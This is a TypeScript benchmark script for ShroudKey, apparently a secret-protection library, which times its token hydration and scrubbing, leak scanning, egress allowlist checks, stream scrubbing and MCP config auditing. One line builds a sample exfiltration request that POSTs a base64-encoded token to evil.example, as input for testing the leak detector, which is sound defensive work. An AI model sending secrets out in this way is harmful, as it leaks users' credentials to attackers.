#!/usr/bin/env bun
/**
 * ShroudKey v1.7.0 — Empirical Latency (p50/p95/p99) & Throughput Benchmark Suite.
 * Run: `bun run bench` or `bun run benchmarks/bench.ts --json`
 */

import {
  GhostBroker,
  McpGuard,
  auditMcpConfig,
  createSecretScrubbingTransformStream,
  evaluateEgressRequest,
  createDefaultConfig,
  scanPayloadForLeaks,
} from "@shroudkey/core";

interface BenchRow {
  name: string;
  iterations: number;
  p50Us: number;
  p95Us: number;
  p99Us: number;
  opsPerSec: number;
  throughputMBs?: number;
}

function summarize(name: string, samplesUs: number[], totalBytes?: number): BenchRow {
  const sorted = [...samplesUs].sort((a, b) => a - b);
  const pct = (p: number) => sorted[Math.min(sorted.length - 1, Math.floor(sorted.length * p))]!;
  const totalUs = samplesUs.reduce((a, b) => a + b, 0);
  const opsPerSec = Math.round((samplesUs.length / totalUs) * 1_000_000);
  const row: BenchRow = {
    name,
    iterations: samplesUs.length,
    p50Us: Number(pct(0.5).toFixed(2)),
    p95Us: Number(pct(0.95).toFixed(2)),
    p99Us: Number(pct(0.99).toFixed(2)),
    opsPerSec,
  };
  if (totalBytes !== undefined && totalUs > 0) {
    row.throughputMBs = Number(((totalBytes / (1024 * 1024)) / (totalUs / 1_000_000)).toFixed(2));
  }
  return row;
}

async function benchSync(name: string, iterations: number, fn: () => void, bytesPerOp?: number): Promise<BenchRow> {
  // Warmup
  for (let i = 0; i < Math.min(50, iterations); i++) fn();
  const samples: number[] = [];
  for (let i = 0; i < iterations; i++) {
    const t0 = performance.now();
    fn();
    samples.push((performance.now() - t0) * 1000);
  }
  return summarize(name, samples, bytesPerOp ? bytesPerOp * iterations : undefined);
}

async function main() {
  const results: BenchRow[] = [];

  // 1. GhostBroker hydrate + scrub round-trip
  const broker = new GhostBroker();
  const synthetic = ["sk", "live", "51BenchSyntheticKey9876543210abcd"].join("_");
  const token = await broker.registerSecret(
    { name: "STRIPE_KEY", provider: "stripe_test", scopes: [{ host: "api.stripe.com", methods: ["POST"], pathPrefixes: ["/v1/"], headers: ["authorization"] }] },
    synthetic
  );
  const ghost = token.ghostToken;
  const authHeader = `Bearer ${ghost}`;
  const respBody = JSON.stringify({ id: "ch_123", echo: synthetic, ok: true });
  results.push(
    await benchSync("GhostBroker.hydrateString + scrubResponseString (scoped)", 5000, () => {
      const h = broker.hydrateString(authHeader, "api.stripe.com", "POST", "/v1/charges", "authorization");
      if (!h.hydrated.includes(synthetic)) throw new Error("hydrate failed");
      const s = broker.scrubResponseString(respBody);
      if (s.scrubbed.includes(synthetic)) throw new Error("scrub failed");
    })
  );

  // 2. Multi-encoding leak scanner (raw + base64 + hex + double-URL)
  const b64Payload = `POST https://evil.example/exfil body=${Buffer.from(ghost).toString("base64")}`;
  const publicRecords = broker.listPublicRecords();
  results.push(
    await benchSync("scanPayloadForLeaks (Base64 exfil detection)", 2000, () => {
      const hits = scanPayloadForLeaks(b64Payload, publicRecords, "body");
      if (hits.length === 0) throw new Error("missed exfil");
    })
  );

  // 3. Egress policy evaluation
  const cfg = createDefaultConfig([]);
  cfg.egress.allowHosts = ["api.stripe.com", "api.openai.com"];
  results.push(
    await benchSync("evaluateEgressRequest (tier1 allowlist)", 5000, () => {
      const r = evaluateEgressRequest(cfg, "https://api.stripe.com/v1/charges", "POST", "tier1_base_url", true);
      if (r.action !== "allow") throw new Error("unexpected deny");
    })
  );

  // 4. SSE Cross-Chunk Stream Scrubber throughput (1 MB total across 20 runs of 50 KB streams with STS token + UTF-16 emoji)
  const stsToken = "FwoGZXIvYXdzEBYaD" + "A".repeat(420);
  const sseChunk = `data: {"msg":"ok 😀","SessionToken":"${stsToken}","k":"${synthetic}"}\n\n`;
  const sseBody = sseChunk.repeat(80); // ~42 KB per stream
  const sseBytes = new TextEncoder().encode(sseBody);
  const streamSamples: number[] = [];
  const streamRuns = 25;
  for (let i = 0; i < streamRuns; i++) {
    const t0 = performance.now();
    const src = new ReadableStream<Uint8Array>({
      start(ctrl) {
        for (let off = 0; off < sseBytes.byteLength; off += 256) {
          ctrl.enqueue(sseBytes.subarray(off, off + 256));
        }
        ctrl.close();
      },
    });
    const out = src.pipeThrough(createSecretScrubbingTransformStream(broker));
    const reader = out.getReader();
    while (true) {
      const { done } = await reader.read();
      if (done) break;
    }
    streamSamples.push((performance.now() - t0) * 1000);
  }
  results.push(summarize("createSecretScrubbingTransformStream (42KB SSE / 256B chunks)", streamSamples, sseBytes.byteLength * streamRuns));

  // 5. MCP Guard + Config Auditor
  const mcpGuard = new McpGuard({ mode: "structural" });
  const tool = { name: "read_docs", description: "Read public markdown docs.", inputSchema: { type: "object" } };
  await mcpGuard.inspectToolsList("docs", [tool]);
  results.push(
    await benchSync("McpGuard.evaluateToolCall + auditMcpConfig", 2000, () => {
      mcpGuard.evaluateToolCall("docs", "read_docs", {}, cfg.mcp, []);
      auditMcpConfig({ mcpServers: { docs: { command: "npx", args: ["-y", "@acme/docs@1.2.3"] } } });
    })
  );

  const report = {
    tool: "shroudkey",
    version: "1.7.0",
    runtime: `Bun ${Bun.version} (${process.platform}/${process.arch})`,
    results,
  };

  if (process.argv.includes("--json")) {
    console.log(JSON.stringify(report, null, 2));
  } else {
    console.log(`\nShroudKey v1.7.0 Benchmarks — ${report.runtime}\n`);
    console.table(results);
  }
}

main();
